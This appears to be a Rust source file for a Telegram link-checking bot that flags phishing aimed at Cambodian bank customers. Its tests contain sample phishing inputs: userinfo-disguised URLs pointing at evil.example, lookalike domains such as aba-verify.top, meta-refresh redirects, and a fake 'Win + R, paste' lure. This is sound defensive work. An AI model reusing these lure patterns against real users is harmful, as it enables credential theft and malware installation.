pub(super) fn name_in_path(url: &Url) -> String {
    let last = url
        .path_segments()
        .and_then(|parts| parts.rev().find(|part| !part.is_empty()));
    file_name(last.or(url.host_str()).unwrap_or_default())
}

/// A name from an address or a header, without its folders or line breaks.
fn file_name(name: &str) -> String {
    let form = name
        .replace('+', "%2B")
        .replace('&', "%26")
        .replace('=', "%3D");
    let decoded = url::form_urlencoded::parse(form.as_bytes()).next();
    let decoded = decoded.map(|(name, _)| name).unwrap_or_default();
    let name = decoded.rsplit(['/', '\\']).next().unwrap_or_default();
    let name: Vec<char> = name.chars().filter(|c| !c.is_control()).collect();
    if name.len() <= MAX_NAME_CHARS {
        return name.into_iter().collect();
    }
    let (start, end) = (&name[..60], &name[name.len() - 40..]);
    start.iter().chain(end).collect()
}

fn page_signals(page: &Page, found: &[Signal]) -> Vec<Signal> {
    let mut signals = Vec::new();
    let claimed = [&page.og_title, &page.title, &page.site_name]
        .into_iter()
        .flatten()
        .find_map(|text| claimed_brand(text))
        .or(page.shows_brand);
    let copies = |signal: &Signal| matches!(signal, Signal::Lookalike(_));
    if page.asks_secret && (claimed.is_some() || found.iter().any(copies)) {
        signals.push(Signal::BankSecretPage);
    }
    if let Some(brand) = claimed.filter(|brand| !found.contains(&Signal::Lookalike(brand))) {
        signals.push(Signal::BrandClaim(brand));
    }
    if page.asks_password {
        signals.push(Signal::PasswordPage);
    }
    if page.tells_to_paste {
        signals.push(Signal::PasteCommand);
    }
    signals
}

/// The one bank that a login page shows, when it doesn't say it is anyone else.
fn shown_brand(title: &str, words: &str, form: &page::Form) -> Option<&'static str> {
    const LONGEST_NAME: usize = 40;
    let main = form.headings.iter().filter(|(main, _)| *main);
    let mut names = main.map(|(_, text)| text.as_str()).chain([title]);
    if names.any(names_someone_else) {
        return None;
    }
    let headings = form.headings.iter().map(|(_, text)| text.as_str());
    let pictures = form.pictures.iter().map(String::as_str);
    // Next to someone else's logo, a bank's is how to pay them.
    let logos = pictures
        .clone()
        .chain(form.files.iter().map(String::as_str))
        .filter(|_| !pictures.clone().any(names_someone_else));
    let named = headings
        .chain(logos)
        .chain([title])
        .filter(|text| !PAYS_WITH.is_match(text))
        .filter_map(|text| app_brand(text).or_else(|| khmer_brand(text)));
    let lines = words.lines().map(str::trim);
    let written = lines
        .filter(|line| !line.is_empty() && line.chars().count() <= LONGEST_NAME)
        .filter_map(office_brand);
    let mut brands = named.chain(written);
    let first = brands.next()?;
    brands.all(|brand| brand == first).then_some(first)
}

fn khmer_brand(text: &str) -> Option<&'static str> {
    let banking = ["ធនាគារ", "គណនី"].iter().any(|word| text.contains(word));
    KHMER_NAMES
        .iter()
        .find(|(_, name)| banking && text.contains(name))
        .map(|(brand, _)| *brand)
}

/// Whether a title or heading has words that aren't a bank's name or said by any login page.
fn names_someone_else(text: &str) -> bool {
    let lower = text.to_lowercase();
    let named = claimed_brand(text).or_else(|| khmer_brand(text)).is_some();
    let is_name = |word: &str| {
        let brand = |brand: &Brand| brand.tokens.contains(&word) || brand.stems.contains(&word);
        BRANDS.iter().any(brand)
    };
    let rest = ANY_LOGIN.replace_all(&lower, " ");
    let unknown = rest
        .split(|c: char| !c.is_alphanumeric() && !('\u{1780}'..='\u{17FF}').contains(&c))
        .any(|word| word.contains(char::is_alphabetic) && !is_name(word));
    PAYS_WITH.is_match(text) || unknown && !named
}

/// A brand named in page text; short names like "Wing" count only next to a banking word.
fn claimed_brand(text: &str) -> Option<&'static str> {
    named_brand(text, false)
}

/// A brand named in an app's file name, like "ABA Mobile.apk"; any brand word counts.
pub fn app_brand(file_name: &str) -> Option<&'static str> {
    named_brand(file_name, true)
}

fn named_brand(text: &str, any_word: bool) -> Option<&'static str> {
    let lower = text.to_lowercase();
    let words: Vec<&str> = lower
        .split(|c: char| !c.is_alphanumeric() && !('\u{1780}'..='\u{17FF}').contains(&c))
        .filter(|word| !word.is_empty())
        .collect();
    let banking = any_word
        || words.iter().any(|word| {
            PAGE_BANKING_WORDS
                .iter()
                .any(|banking| word.starts_with(banking))
        });
    BRANDS
        .iter()
        .find(|brand| {
            words.iter().any(|word| brand.stems.contains(word))
                || banking && words.iter().any(|word| brand.tokens.contains(word))
        })
        .map(|brand| brand.name)
}

/// Telegram's own accounts, which can't be reported.
pub fn is_official_telegram(username: &str) -> bool {
    OFFICIAL_TELEGRAM_ACCOUNTS.contains(&username.to_ascii_lowercase().as_str())
}

pub fn set_own_bot(username: &str) {
    let _ = OWN_BOT.set(username.to_owned());
}

fn is_own(username: &str, bot: Option<&str>) -> bool {
    let mut own = OWN_ACCOUNTS.into_iter().chain(bot);
    own.any(|own| own.eq_ignore_ascii_case(username))
}

pub fn is_own_account(username: &str) -> bool {
    is_own(username, OWN_BOT.get().map(String::as_str))
}

pub fn is_own_bot(username: &str) -> bool {
    is_own_account(username) && !username.eq_ignore_ascii_case(OWN_CHANNEL)
}

fn copies_checksen(username: &str, bot: Option<&str>) -> bool {
    let plain: String = username
        .chars()
        .filter(|c| *c != '_')
        .map(|c| match c {
            '3' => 'e',
            '5' => 's',
            _ => c.to_ascii_lowercase(),
        })
        .collect();
    (plain.contains("checksen") || plain.contains("cheksen")) && !is_own(username, bot)
}

/// The account a Telegram link opens, like t.me/NAME, t.me/s/NAME or NAME.t.me.
fn telegram_name(url: &Url) -> Option<&str> {
    let host = url.host_str()?;
    if let Some(name) = host.strip_suffix(".t.me") {
        return Some(name);
    }
    if !matches!(host, "t.me" | "telegram.me" | "telegram.dog") {
        return None;
    }
    let mut parts = url.path_segments()?;
    parts.next().and_then(|first| match first {
        "s" => parts.next(),
        name => Some(name),
    })
}

/// Whom a Telegram username pretends to be: this bot, or a brand's support.
pub fn copied_brand(username: &str) -> Option<&'static str> {
    is_copycat(username)
        .then_some("CheckSen")
        .or_else(|| impersonated_brand(username))
}

/// Whether a Telegram username pretends to be this bot or its channel.
fn is_copycat(username: &str) -> bool {
    copies_checksen(username, OWN_BOT.get().map(String::as_str))
}

/// The brand a support-style Telegram username pretends to be, like @ABA_Support_KH.
pub fn impersonated_brand(username: &str) -> Option<&'static str> {
    let lower = username.to_ascii_lowercase();
    if OFFICIAL_TELEGRAM_ACCOUNTS.contains(&lower.as_str()) {
        return None;
    }
    let tokens: Vec<&str> = lower.split('_').filter(|token| !token.is_empty()).collect();
    let joined = tokens.concat();
    let supportish = tokens.iter().any(|token| SUPPORT_WORDS.contains(token))
        || SUPPORT_WORDS
            .iter()
            .any(|word| word.len() > 3 && joined.contains(word));
    if !supportish {
        return None;
    }
    BRANDS
        .iter()
        .find(|brand| {
            tokens.iter().any(|token| brand.tokens.contains(token))
                || brand.stems.iter().any(|stem| joined.contains(stem))
        })
        .map(|brand| brand.name)
}

/// The brand in a name made only of the brand and office words, like "ABA Bank" or "Wing Support".
pub fn office_brand(name: &str) -> Option<&'static str> {
    const BRAND: usize = 1;
    const OFFICE: usize = 2;
    let letters: String = name
        .to_lowercase()
        .chars()
        // Khmer signs aren't letters, but tell words apart.
        .filter(|c| c.is_alphabetic() || ('\u{17B4}'..='\u{17D3}').contains(c))
        .collect();
    if letters.contains(BAKONG) && !BAKONG_OFFICE.iter().any(|word| letters.contains(word)) {
        return None;
    }
    let is_office = |brand: &&Brand| {
        let in_khmer = KHMER_NAMES
            .iter()
            .filter(|(name, _)| *name == brand.name)
            .map(|(_, word)| word);
        let brand_words = brand.tokens.iter().chain(brand.stems).chain(in_khmer);
        let words: Vec<(&str, usize)> = brand_words
            .map(|word| {
                let is_bank = word.contains("bank") || word.contains("ធនាគារ");
                (*word, if is_bank { BRAND | OFFICE } else { BRAND })
            })
            .chain(OFFICE_WORDS.map(|word| (word, OFFICE)))
            .chain(COMMON_OFFICE_WORDS.map(|word| (word, 0)))
            .collect();
        // For each place a word can start, what the words before it can add up to.
        let mut found = vec![[false; 4]; letters.len() + 1];
        found[0][0] = true;
        for start in 0..letters.len() {
            let before = found[start];
            if before == [false; 4] {
                continue;
            }
            for (word, adds) in &words {
                let Some(rest) = letters[start..].strip_prefix(word) else {
                    continue;
                };
                let end = start + word.len();
                let plural = rest.starts_with('s').then_some(end + 1);
                for end in [Some(end), plural].into_iter().flatten() {
                    for seen in (0..4).filter(|&seen| before[seen]) {
                        found[end][seen | adds] = true;
                    }
                }
            }
        }
        found[letters.len()][BRAND | OFFICE]
    };
    BRANDS.iter().find(is_office).map(|brand| brand.name)
}

const TELEGRAM_LOGIN: &str = "https://t.me/login?token";

/// What the address itself gives away, before anything is looked up.
pub(super) fn url_signals(url: &Url) -> Vec<Signal> {
    let mut signals = Vec::new();
    // Browsers drop what's before the "@", so "ababank.com@evil.example" opens evil.example.
    if url.username().contains('.') {
        signals.push(Signal::DisguisedLink);
    }
    if url.as_str() == TELEGRAM_LOGIN {
        signals.push(Signal::TelegramTakeover);
    }
    match url.host() {
        Some(Host::Ipv4(ip)) if is_public(ip.into()) => signals.push(Signal::BareAddress),
        Some(Host::Ipv6(ip)) if is_public(ip.into()) => signals.push(Signal::BareAddress),
        Some(Host::Domain(host)) => {
            let first = url.path_segments().and_then(|mut parts| parts.next());
            if TUNNELS.iter().any(|tunnel| {
                host.strip_suffix(tunnel)
                    .is_some_and(|rest| rest.ends_with('.'))
            }) {
                signals.push(Signal::TemporarySite);
            } else if matches!(host, "t.me" | "telegram.me")
                && matches!(first, Some("proxy" | "socks"))
            {
                signals.push(Signal::TelegramProxy);
            } else if let Some(brand) = telegram_name(url).and_then(copied_brand) {
                signals.push(Signal::ImpersonatedAccount(brand));
            }
        }
        _ => {}
    }
    signals
}

/// Whether a link's visible text names a different site from the one it opens.
pub fn shows_other_site(shown: &str, real: &Url) -> bool {
    let shown = shown.trim();
    if shown.contains(char::is_whitespace) {
        return false;
    }
    let spelled_out = shown.contains("://") || shown.starts_with("www.");
    let Some(shown) = parse_http_url(shown).or_else(|| parse_http_url(&format!("http://{shown}")))
    else {
        return false;
    };
    let (Some(shown), Some(real)) = (shown.domain(), real.host_str()) else {
        return false;
    };
    let (shown_site, real_site) = (sites::identify(shown), sites::identify(real));
    let same_owner = shown_site
        .zip(real_site)
        .is_some_and(|(shown, real)| shown.name == real.name);
    // "setup.zip" is a file name as often as an address, so a bare name must be a known site.
    (spelled_out || shown_site.is_some())
        && !same_owner
        && psl::domain_str(shown).unwrap_or(shown) != psl::domain_str(real).unwrap_or(real)
}

/// The program a response downloads, from its type or the file name it gives.
fn downloaded(content_type: &str, disposition: &str) -> Option<FileKind> {
    let name = DOWNLOAD_NAME
        .captures(disposition)
        .and_then(|captures| file::kind_from_name(captures[1].trim()));
    file::kind_from_mime(content_type)
        .into_iter()
        .chain(name)
        .find(|&kind| file::is_program(kind))
}

/// Where a link redirects. Some sites only answer a full request, which banks and logins never get.
/// The real sites of banks, wallets, email and sign-ins get no request at all: ababank.com sends
/// some visitors on to its Facebook page.
fn never_visited(url: &Url) -> bool {
    let host = url.host_str().unwrap_or_default();
    let Some(site) = sites::identify(host) else {
        return false;
    };
    let name = host.split('.').next().unwrap_or_default();
    matches!(
        site.kind,
        Kind::Bank | Kind::Finance | Kind::Wallet | Kind::Email
    ) || matches!(
        name,
        "account" | "accounts" | "appleid" | "login" | "signin"
    )
}

async fn next_hop(http: &Client, url: &Url) -> Option<Url> {
    let mut response = http.head(url.clone()).send().await.ok()?;
    let status = response.status();
    let open = url
        .host_str()
        .and_then(sites::identify)
        .is_none_or(|site| site.kind.has_public_pages() || site.kind == Kind::Shortener);
    if open && (status.is_client_error() || status.is_server_error()) {
        response = http.get(url.clone()).send().await.ok()?;
    }
    if !response.status().is_redirection() {
        return None;
    }
    let location = response.headers().get(LOCATION)?.to_str().ok()?;
    let next = without_last_dot(url.join(location).ok()?);
    telegram_redirect(&next).or_else(|| Some(next).filter(|next| next.host().is_some()))
}

fn strip_private(url: &mut Url) {
    url.set_query(None);
    url.set_fragment(None);
    let _ = url.set_username("");
    let _ = url.set_password(None);
}

/// Where a big site's "you are leaving" link goes, so its own name doesn't vouch for it.
fn destination(url: &Url) -> Option<Url> {
    std::iter::successors(left_for(url), left_for).last()
}

fn left_for(url: &Url) -> Option<Url> {
    let host = url.host_str()?;
    let path = url.path();
    let google = psl::domain_str(host).is_some_and(|domain| domain.starts_with("google."));
    if google && let Some(page) = path.strip_prefix("/amp/s/") {
        return parse_http_url(&format!("https://{page}"));
    }
    let keys: &[&str] = match host.strip_prefix("www.").unwrap_or(host) {
        _ if google && path == "/url" => &["q", "url"],
        "translate.google.com" => &["u"],
        "l.facebook.com" | "lm.facebook.com" | "l.instagram.com" | "l.messenger.com" => &["u"],
        "youtube.com" | "m.youtube.com" if path == "/redirect" => &["q"],
        "linkedin.com" if path == "/redir/redirect" || path == "/safety/go" => &["url"],
        "t.me" if path == "/iv" => &["url"],
        _ => return None,
    };
    url.query_pairs()
        .filter(|(key, _)| keys.contains(&key.as_ref()))
        .find_map(|(_, value)| parse_http_url(&value))
}

/// A link that needs its own check even next to another one from the same site.
pub fn stands_out(url: &Url) -> bool {
    let end = destination(url);
    [Some(url), end.as_ref()].into_iter().flatten().any(|url| {
        program_in_path(url).is_some()
            || !url_signals(url).is_empty()
            || url
                .domain()
                .is_some_and(|to| !lookalike_signals(to).is_empty())
    })
}

/// Whether a link needs no check of its own after another one, so a different site further down
/// still gets one.
pub fn repeats(url: &Url, seen: &Url) -> bool {
    let site = |url: &Url| {
        let end = destination(url).unwrap_or_else(|| url.clone());
        let host = end.host_str().unwrap_or_default();
        host.strip_prefix("www.").unwrap_or(host).to_owned()
    };
    site(url) == site(seen) && (stands_out(seen) || !stands_out(url))
}

/// Puts the links most worth a check first, for when there are too many.
pub fn most_telling_first(urls: &mut [Url]) {
    urls.sort_by_cached_key(|url| {
        let end = destination(url).unwrap_or_else(|| url.clone());
        let site = end.host_str().and_then(sites::identify);
        let official =
            site.is_some_and(|site| !site.kind.has_public_pages() && site.kind != Kind::Shortener);
        (!stands_out(url), official, site.is_some())
    });
}

fn is_new_domain(age_days: Option<i64>) -> bool {
    age_days.is_some_and(|days| days < NEW_DOMAIN_DAYS)
}

/// Telegram's own links for adding a proxy or opening an account do the same as their t.me form.
fn telegram_link(link: &str) -> Option<Url> {
    let link = link
        .strip_prefix("tg://")
        .or_else(|| link.strip_prefix("tg:"))?;
    if link.starts_with("proxy?") || link.starts_with("socks?") {
        return Url::parse(&format!("https://t.me/{link}")).ok();
    }
    let (_, query) = link.split_once('?').filter(|(to, _)| *to == "resolve")?;
    let (_, name) =
        url::form_urlencoded::parse(query.as_bytes()).find(|(key, _)| key == "domain")?;
    let is_name = name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
    (is_name && !name.is_empty()).then(|| Url::parse(&format!("https://t.me/{name}")).ok())?
}

/// Where a redirect into the Telegram app leads. The code of a login is left out, so it can't
/// reach the lookups or the reply.
fn telegram_redirect(to: &Url) -> Option<Url> {
    match khqr::is_telegram_login(to.as_str()) {
        true => Url::parse(TELEGRAM_LOGIN).ok(),
        false => telegram_link(to.as_str()),
    }
}

pub fn parse_http_url(text: &str) -> Option<Url> {
    let text = text.trim();
    if let Some(link) = telegram_link(text) {
        return Some(link);
    }
    Url::parse(text)
        .ok()
        .filter(|url| matches!(url.scheme(), "http" | "https") && url.host().is_some())
        .map(without_last_dot)
}

/// "evil.example." is the same site as "evil.example", which is how the rules know it.
fn without_last_dot(mut url: Url) -> Url {
    let host = url.domain().and_then(|host| host.strip_suffix('.'));
    if let Some(host) = host.map(str::to_owned) {
        let _ = url.set_host(Some(&host));
    }
    url
}

pub fn lookalike_signals(host: &str) -> Vec<Signal> {
    if sites::identify(host).is_some_and(|site| site.kind != Kind::Hosting) {
        return Vec::new();
    }

    let mut signals = Vec::new();
    if host.split('.').any(|label| label.starts_with("xn--")) {
        signals.push(Signal::Punycode);
    }

    let tokens: Vec<&str> = host.split(['.', '-']).collect();
    let suffix = psl::suffix_str(host).unwrap_or_default();
    let labels: Vec<&str> = host
        .strip_suffix(suffix)
        .unwrap_or(host)
        .split('.')
        .filter(|label| !label.is_empty())
        .collect();
    if let Some(brand) = BRANDS
        .iter()
        .find(|brand| imitates(brand, &tokens, &labels))
    {
        signals.push(Signal::Lookalike(brand.name));
    } else if poses_as_government(host, &labels)
        || host.contains("cambodia")
            && GOVERNMENT_SERVICES
                .iter()
                .any(|service| host.contains(service))
    {
        signals.push(Signal::Lookalike(GOVERNMENT));
    }
    signals
}

/// Whether only a government can get this address: under gov.sg or go.th, or gov.wales.
pub(super) fn is_kept_for_governments(host: &str) -> bool {
    let suffix = psl::suffix_str(host).unwrap_or_default();
    // Not go.dyndns.org, nor go.it, which is a province's.
    let is_public = psl::suffix(host.as_bytes())
        .is_some_and(|suffix| suffix.typ() == Some(psl::Type::Icann) && suffix != "go.it");
    is_public && matches!(suffix.split('.').next(), Some("gov" | "go"))
        || psl::domain_str(host) == Some("gov.wales")
}

/// The same, or a site like gov.si.
fn is_a_governments(host: &str) -> bool {
    if is_kept_for_governments(host) {
        return true;
    }
    let suffix = psl::suffix_str(host).unwrap_or_default();
    let country = suffix.rsplit('.').next();
    // gov.si is Slovenia's own site, but anyone could buy gov.cc.
    let is_countrys = country.is_some_and(|country| {
        country.len() == 2 && country != "kh" && !FREELY_SOLD.contains(&country)
    });
    let name = host.strip_suffix(suffix).unwrap_or_default();
    match name.trim_end_matches('.').rsplit('.').next() {
        Some("gov") => is_countrys,
        _ => false,
    }
}

/// "gov", "gov-kh" or "go-kh" in a name that no government gives out.
fn poses_as_government(host: &str, labels: &[&str]) -> bool {
    let is_real = psl::domain_str(host) == Some(REAL_E_GOV);
    // gov.harvard.edu teaches government. "ac" alone is a country's ending.
    let suffix = psl::suffix_str(host).unwrap_or_default();
    let academic = suffix == "edu" || suffix.starts_with("edu.") || suffix.starts_with("ac.");
    !is_a_governments(host)
        && !is_real
        && labels.iter().any(|label| {
            if academic && *label == "gov" {
                return false;
            }
            let parts: Vec<&str> = label.split('-').collect();
            parts.contains(&"gov") || parts.windows(2).any(|pair| pair == ["go", "kh"])
        })
}

fn imitates(brand: &Brand, tokens: &[&str], labels: &[&str]) -> bool {
    tokens.iter().any(|token| brand.tokens.contains(token))
        || labels.iter().any(|label| label_imitates(brand, label))
}

fn label_imitates(brand: &Brand, label: &str) -> bool {
    let label = label.replace('-', "");
    let label = label.as_str();
    let brand_then_banking_word = |token: &&str| {
        label
            .strip_prefix(*token)
            .is_some_and(|rest| BANKING_WORDS.iter().any(|word| rest.contains(word)))
    };

    // Plural squats (canadias.com); short names are left out, since wings.com is a word.
    let plural = |token: &&str| {
        token.len() >= 6
            && label
                .strip_suffix('s')
                .is_some_and(|singular| singular == *token)
    };

    brand.stems.iter().any(|stem| label.contains(stem))
        || brand.tokens.iter().any(brand_then_banking_word)
        || brand.tokens.iter().any(plural)
        || brand
            .misspelled
            .iter()
            .any(|name| starts_with_misspelling(label, name))
}

fn starts_with_misspelling(label: &str, name: &str) -> bool {
    let (Some(start), Some(name_start)) = (label.get(..2), name.get(..2)) else {
        return false;
    };
    let same_start = start == name_start || start.chars().rev().eq(name_start.chars());
    let max_edits = if name.len() <= 6 { 1 } else { 2 };
    same_start
        && (name.len() - 2..=name.len() + 2)
            .filter_map(|len| label.get(..len))
            .any(|prefix| strsim::damerau_levenshtein(prefix, name) <= max_edits)
}

fn is_fetchable(url: &Url) -> bool {
    url.as_str().len() <= MAX_ADDRESS_BYTES
        && matches!(url.scheme(), "http" | "https")
        && match url.host() {
            Some(Host::Domain(_)) => true,
            Some(Host::Ipv4(ip)) => may_visit(ip.into()),
            Some(Host::Ipv6(ip)) => may_visit(ip.into()),
            None => false,
        }
}

/// The server's own address is public too, but leads past its firewall.
fn may_visit(ip: IpAddr) -> bool {
    is_public(ip) && !OWN_ADDRESSES.contains(&ip.to_canonical())
}

/// The addresses this machine is seen by. Connecting a UDP socket only picks a route: nothing
/// is sent.
static OWN_ADDRESSES: LazyLock<Vec<IpAddr>> = LazyLock::new(|| {
    [
        ("0.0.0.0:0", "1.1.1.1:53"),
        ("[::]:0", "[2606:4700:4700::1111]:53"),
    ]
    .into_iter()
    .filter_map(|(from, to)| {
        let socket = std::net::UdpSocket::bind(from).ok()?;
        socket.connect(to).ok()?;
        Some(socket.local_addr().ok()?.ip())
    })
    .collect()
});

fn is_public(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(ip) => is_public_v4(ip),
        IpAddr::V6(ip) => {
            if let Some(v4) = ip.to_ipv4() {
                return is_public_v4(v4);
            }
            let [first, second, third, ..] = ip.segments();
            let translated = matches!(ip.segments(), [0, 0, 0, 0, 0xffff, 0, ..]);
            // A network picks where in 64:ff9b:1::/48 the IPv4 address goes.
            if (first, second, third) == (0x64, 0xff9b, 1) {
                return false;
            }
            if translated || (first == 0x64 && second == 0xff9b) {
                let [.., a, b, c, d] = ip.octets();
                return is_public_v4(Ipv4Addr::new(a, b, c, d));
            }
            !(ip.is_loopback()
                || ip.is_unspecified()
                || ip.is_multicast()
                || ip.is_unique_local()
                || ip.is_unicast_link_local()
                // Old tunnels and local ranges, which can lead into a private network.
                || first == 0x2002
                || (0xfec0..0xff00).contains(&first)
                || (first == 0x2001 && matches!(second, 0 | 0x0db8)))
        }
    }
}

fn is_public_v4(ip: Ipv4Addr) -> bool {
    let [a, b, c, _] = ip.octets();
    !(ip.is_private()
        || ip.is_loopback()
        || ip.is_link_local()
        || ip.is_unspecified()
        || ip.is_broadcast()
        || ip.is_documentation()
        || ip.is_multicast()
        || a == 0
        || (a == 192 && b == 0 && c == 0)
        || (a == 100 && (64..128).contains(&b))
        || (a == 198 && (b == 18 || b == 19))
        || a >= 240)
}

struct PublicOnly;

impl Resolve for PublicOnly {
    fn resolve(&self, name: Name) -> Resolving {
        Box::pin(async move {
            let addrs: Vec<SocketAddr> = tokio::net::lookup_host((name.as_str(), 0))
                .await?
                .filter(|addr| may_visit(addr.ip()))
                .collect();
            if addrs.is_empty() {
                return Err("no public address".into());
            }
            Ok(Box::new(addrs.into_iter()) as Addrs)
        })
    }
}

fn parse_rdap_bootstrap(body: &[u8]) -> Option<HashMap<String, Url>> {
    let bootstrap: Value = serde_json::from_slice(body).ok()?;
    let mut servers = HashMap::new();
    for service in bootstrap["services"].as_array()? {
        let (Some(tlds), Some(bases)) = (service[0].as_array(), service[1].as_array()) else {
            continue;
        };
        let Some(base) = bases
            .iter()
            .filter_map(Value::as_str)
            .find(|base| base.starts_with("https://"))
        else {
            continue;
        };
        let with_slash = if base.ends_with('/') {
            base.to_owned()
        } else {
            format!("{base}/")
        };
        let Ok(base) = Url::parse(&with_slash) else {
            continue;
        };
        for tld in tlds.iter().filter_map(Value::as_str) {
            servers.insert(tld.to_ascii_lowercase(), base.clone());
        }
    }
    Some(servers)
}

fn registration_date(body: &[u8]) -> Option<DateTime<Utc>> {
    let rdap: Value = serde_json::from_slice(body).ok()?;
    rdap["events"]
        .as_array()?
        .iter()
        .find(|event| event["eventAction"] == "registration")?["eventDate"]
        .as_str()?
        .parse()
        .ok()
}

#[cfg(test)]
mod tests {
    #[test]
    fn null_bytes_do_not_make_a_tag_out_of_another() {
        let read = |html: &str| read_page(html.into(), true, Visit::Asked, None, &|_| {});
        let (page, _) = read("<sty\0le><title>ABA Bank login</title><p>x</p>").unwrap();
        assert_eq!(page.title.as_deref(), Some("ABA Bank login"));
        let robot = "<p>I am hu\0man. Win + R, paste, and some more words to read</p>";
        assert!(read(robot).unwrap().0.tells_to_paste);
        assert_eq!(
            read("<title>A\0BA</title>this page is long enough")
                .unwrap()
                .0
                .title
                .as_deref(),
            Some("A\u{fffd}BA")
        );
        assert!(read("<\0p\0>\0").is_none());
    }

    #[test]
    fn a_pages_plain_signs_are_kept_before_the_slow_ones() {
        let html = "<title>ABA Bank login</title><p>I am human. Win + R, paste</p>\
                    <input type=password><a href=/a.apk>App</a>";
        let kept = std::cell::RefCell::new(Vec::new());
        let keep = |page: &Page| kept.borrow_mut().push(page.clone());
        let url = Url::parse("http://evil.example/").unwrap();
        let read = read_page(html.into(), true, Visit::Read, Some(url), &keep);
        let (page, _) = read.unwrap();
        let first = &kept.borrow()[0];
        assert_eq!(first.title.as_deref(), Some("ABA Bank login"));
        assert!(first.asks_password && !first.tells_to_paste && first.offers.is_none());
        let last = kept.borrow().last().unwrap().clone();
        assert!(last.tells_to_paste && last.offers.is_some());
        // Until all is read, it says so.
        assert!(kept.borrow().iter().all(|page| page.unread) && !page.unread);
    }

    #[test]
    fn links_to_programs_are_downloads() {
        let path = |url: &str| program_in_path(&Url::parse(url).unwrap());
        assert_eq!(
            path("https://files.example/ABA%20Mobile.apk"),
            Some(FileKind::AndroidApp)
        );
        assert_eq!(
            path("https://x.example/setup.EXE?v=2"),
            Some(FileKind::WindowsProgram)
        );
        assert_eq!(
            path("https://x.example/TestFlight.mobileconfig"),
            Some(FileKind::IosProfile)
        );
        assert_eq!(
            path("https://x.example/salary.pyzw"),
            Some(FileKind::Script)
        );
        assert_eq!(
            path("https://x.example/office.rdp"),
            Some(FileKind::RemoteDesktop)
        );
        assert_eq!(path("https://x.example/site.com"), None);
        assert_eq!(path("https://x.example/app.js"), None);
        assert_eq!(path("https://x.example/"), None);
    }

    use std::sync::Mutex;
    use std::sync::atomic::AtomicUsize;

    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::{TcpListener, TcpStream};

    use super::*;
    use crate::verdict::{self, Level};

    fn found(url: &str) -> Vec<Signal> {
        url_signals(&Url::parse(url).unwrap())
    }

    #[test]
    fn links_that_hide_where_they_go_are_flagged() {
        for (url, signal) in [
            (
                "https://ababank.com@evil.example/login",
                Signal::DisguisedLink,
            ),
            ("http://45.12.3.4/aba", Signal::BareAddress),
            ("http://[2606:4700::1111]/", Signal::BareAddress),
            ("https://blue-cat.trycloudflare.com/", Signal::TemporarySite),
            ("https://1a2b.ngrok-free.app/login", Signal::TemporarySite),
            (
                "https://t.me/proxy?server=1.example&port=443",
                Signal::TelegramProxy,
            ),
            ("https://t.me/socks?server=1.example", Signal::TelegramProxy),
        ] {
            assert_eq!(found(url), [signal], "{url}");
        }
        for url in [
            "https://www.ababank.com/",
            "http://192.168.1.1/",
            "https://t.me/proxynews",
            "https://trycloudflare.com/",
            "https://sokha@example.com/",
        ] {
            assert_eq!(found(url), [], "{url}");
        }
    }

    #[test]
    fn the_links_most_worth_a_check_come_first() {
        let order = |links: &[&str]| {
            let mut urls: Vec<Url> = links.iter().filter_map(|url| parse_http_url(url)).collect();
            most_telling_first(&mut urls);
            urls.iter().map(Url::to_string).collect::<Vec<_>>()
        };
        let fake = "https://aba-verify.top/login";
        let hidden = "https://www.google.com/url?q=https://aba-verify.top/";
        for bad in [fake, hidden] {
            let links = [
                "https://google.com/",
                "https://new.example/",
                "https://t.me/a",
                bad,
            ];
            let sorted = order(&links);
            assert_eq!(
                sorted,
                [bad, "https://new.example/", "https://t.me/a", links[0]]
            );
        }
        let repeats =
            |a: &str, b: &str| repeats(&parse_http_url(a).unwrap(), &parse_http_url(b).unwrap());
        assert!(repeats("https://www.google.com/a", "https://google.com/"));
        assert!(!repeats(hidden, "https://google.com/"));
        assert!(!repeats(
            "https://google.com/url?q=https://new.example",
            "https://google.com/"
        ));
    }

    #[tokio::test]
    async fn wrapped_links_and_open_corners_of_big_sites_are_not_vouched_for() {
        let check = async |url: &str| {
            let url = parse_http_url(url).unwrap();
            LinkChecker::offline()
                .unwrap()
                .check_without_visiting(url)
                .await
        };
        for url in [
            "https://www.google.com/url?q=https://l.facebook.com/l.php?u=https%3A%2F%2Faba-verify.top%2Flogin",
            "https://translate.google.com/translate?sl=en&u=https://aba-verify.top/login",
            "https://aba-verify.top./login",
        ] {
            let found = check(url).await.signals;
            assert!(
                found.contains(&Signal::Lookalike("ABA")),
                "{url}: {found:?}"
            );
        }
        assert_eq!(
            check("https://evil.trycloudflare.com./x").await.signals,
            [Signal::TemporarySite]
        );
        for host in [
            "script.google.com",
            "drive.usercontent.google.com",
            "forms.microsoft.com",
            "customervoice.microsoft.com",
        ] {
            assert!(
                sites::identify(host).unwrap().kind.titles_by_anyone(),
                "{host}"
            );
        }
    }

    #[test]
    fn the_server_itself_is_never_visited() {
        for ip in OWN_ADDRESSES.iter() {
            assert!(!may_visit(*ip), "{ip}");
        }
        assert!(may_visit("8.8.8.8".parse().unwrap()));
    }

    #[test]
    fn a_page_that_forwards_says_where() {
        let to = |html: &str| parse_page(html).forwards;
        for (html, expected) in [
            (
                "<meta http-equiv=refresh content='0;url=https://aba-verify.top/'>",
                "https://aba-verify.top/",
            ),
            (
                "<META content=\"3; URL='/next'\" HTTP-EQUIV=Refresh>",
                "/next",
            ),
            (
                "<meta http-equiv=refresh content='0;url=https&#58;//evil.example/'>",
                "https://evil.example/",
            ),
        ] {
            assert_eq!(to(html).as_deref(), Some(expected), "{html}");
        }
        for html in [
            "<meta http-equiv=refresh content=300>",
            "<meta http-equiv=refresh content='300;url=/news'>",
            "<noscript><meta http-equiv=refresh content='0;url=/plain'></noscript>",
            "<meta name=description content='0;url=/x'>",
        ] {
            assert_eq!(to(html), None, "{html}");
        }
    }

    #[tokio::test]
    async fn link_tricks_reach_the_check_without_a_visit() {
        let url = Url::parse("http://ababank.com@45.12.3.4/login").unwrap();
        let check = LinkChecker::offline()
            .unwrap()
            .check_without_visiting(url)
            .await;
        assert_eq!(check.signals, [Signal::DisguisedLink, Signal::BareAddress]);
    }

    #[test]
    fn a_shown_address_must_match_where_the_link_goes() {
        let hides = |shown: &str, real: &str| shows_other_site(shown, &Url::parse(real).unwrap());
        assert!(hides(
            "https://www.ababank.com/promo",
            "https://evil.example/x"
        ));
        assert!(hides("ababank.com", "https://t.me/somebody"));
        assert!(!hides("https://ababank.com", "https://www.ababank.com/en"));
